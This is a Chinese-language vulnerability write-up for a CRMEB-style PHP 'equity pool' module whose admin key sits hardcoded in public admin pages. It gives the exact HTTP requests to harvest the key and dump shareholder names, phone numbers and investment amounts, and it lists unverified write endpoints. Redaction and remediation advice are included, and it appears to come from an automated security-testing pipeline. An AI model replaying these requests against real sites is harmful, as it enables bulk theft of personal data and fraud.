# 权益池 /equity_pool/api.php —— query 参数 admin_key 鉴权 + 密钥硬编码在公开前端页面

## 适用面
- 自研「权益池 / 股权释放 / 资金池」PHP 模块，接口收敛在单文件 `/equity_pool/api.php`，用 `action=` 分发、用 query 参数 `admin_key` 做管理鉴权。
- 管理端是无框架静态页：`/equity_pool/admin/equity_pool_overview.html`、`equity_pool_shareholders.html`、`equity_pool_releases.html`（CRMEB 系站点二开常见形态，可与 `/sys/profit_pool/*` 并存）。
- 与本模块的另一类问题（`/sys/profit_pool/*` 路由漏挂会话中间件）**根因不同**：本处鉴权逻辑存在，只是凭据写死在前端；两者应分开判定、分开取证。

## 前置条件
- 无需账号、无需 Cookie / Token / Authorization。
- 必须能直连源站 443，建议 `--noproxy '*'`（本地代理会改源 IP 并可能返回代理页，把「403」误判成「key 错」）。
- `admin_key` 为固定字符串（不随会话/时间变化），从任一公开 admin 页面即可取得。

## 请求与回显

### 1) 公开页面泄露密钥（无需登录）
```
GET /equity_pool/admin/equity_pool_shareholders.html HTTP/1.1
Host: <target>
User-Agent: <UA>
```
```
HTTP/1.1 200 OK   (9526 字节)
... <script> var ADMIN_KEY = '<REDACTED>'; ... </script>
```
```
GET /equity_pool/admin/equity_pool_releases.html HTTP/1.1
Host: <target>
```
```
HTTP/1.1 200 OK
... var ADMIN_KEY = '<REDACTED>'; ...   # 同一密钥，第二处泄露点
```

### 2) 未登录读取全量股东权益数据
```
GET /equity_pool/api.php?action=status&admin_key=<REDACTED> HTTP/1.1
Host: <target>
User-Agent: <UA>
```
```
HTTP/1.1 200 OK   (26397 字节)
{"code":0,"message":"success","data":{
  "pool_current":192358.72,
  "current_round":19,
  "current_target":262144,
  "shareholders":[
    {"uid":"1036","nickname":"*","phone":"155****7050",
     "participate_amount":"20000.00","round_detail":[...]},
    ...
  ]
}}
```
> 实拍回显中 nickname 为真实中文姓名、phone 为完整 11 位手机号、participate_amount 为真实参与金额，round_detail 含逐轮释放明细。入库已脱敏，勿把原始 PII 抄进报告/工单。

### 3) 负控：去掉 admin_key 即被拒
```
GET /equity_pool/api.php?action=status HTTP/1.1
Host: <target>
```
```
HTTP/1.1 200 OK
{"code":403,"message":"admin_key 无效","data":null}
```
（注意：HTTP 状态码仍是 200，鉴权结论要看 body 里的 `code`，不能只看状态码。）

## 判据速记
| 现象 | 结论 |
|---|---|
| 公开页面 JS 含 `var ADMIN_KEY = '...'` | 密钥公开，进入下一步 |
| `action=status&admin_key=<KEY>` → 200 + `code:0` + shareholders 非空 | 成立（未授权读取 PII） |
| 同一请求去掉 key → `{"code":403,"message":"admin_key 无效"}` | 鉴权确实依赖该 key，属「凭据公开」型越权 |
| 去掉 key 仍返回 200 + 数据 | 不是本条，属接口完全无鉴权（另记一条，根因不同） |
| 404 / 页面跳登录 | 模块不存在或管理页已加会话，转去 JS 资源里找常量 |

## 写操作面（页面 JS 中可见，本次未执行，未验证）
页面 JS 还存在以下调用，同一公开密钥即可发起，属于**未验证**的攻击面，`high` 严重度主要来自读侧 PII：
```
POST /equity_pool/api.php?action=grant&admin_key=<KEY>      body: round
POST /equity_pool/api.php?action=daily_toggle&admin_key=<KEY> body: date, on
```
要验证写侧，只能用**无副作用**方式：`daily_toggle` 用当前相同值提交再复原（`on` 提交原状态），提交前后各读一次 `action=status` 对比；`grant` 涉及资金发放，**不要**在真实业务上执行，最多观察参数校验回显（缺参 → 报错文案），不要构造有效 round。

## 影响
- 一次请求导出约 26KB 结构化数据：股东真实姓名、手机号、参与金额、逐轮释放明细、资金池余额与当前轮次。属个人信息批量泄露，可直接用于精准社工/欺诈。
- 密钥跨模块复用（两个页面同一 key、读接口与写接口同一 key），拿到一次即可覆盖该模块全部管理面。

## 修复要点（给报告用）
1. 前端不得承载任何管理凭据，`ADMIN_KEY` 从页面/JS 中彻底移除并**轮换**（已泄露的 key 视为永久失效）；
2. 管理接口改走服务端会话/签名鉴权，不要用固定 query 参数；
3. 管理页本身应要求登录，而非仅靠页面不展示数据；
4. 对已泄露区间做访问日志审计（`action=status` 的异常调用量）。

## 取证路径（原样保留）
- `/opt/artex/data/tasks/125/i3818/val_*_equity_status.txt`（status 响应原文）
- `/opt/artex/data/tasks/125/i3818/p2_*_equity_pool_*.html`（两个 admin 页面原文）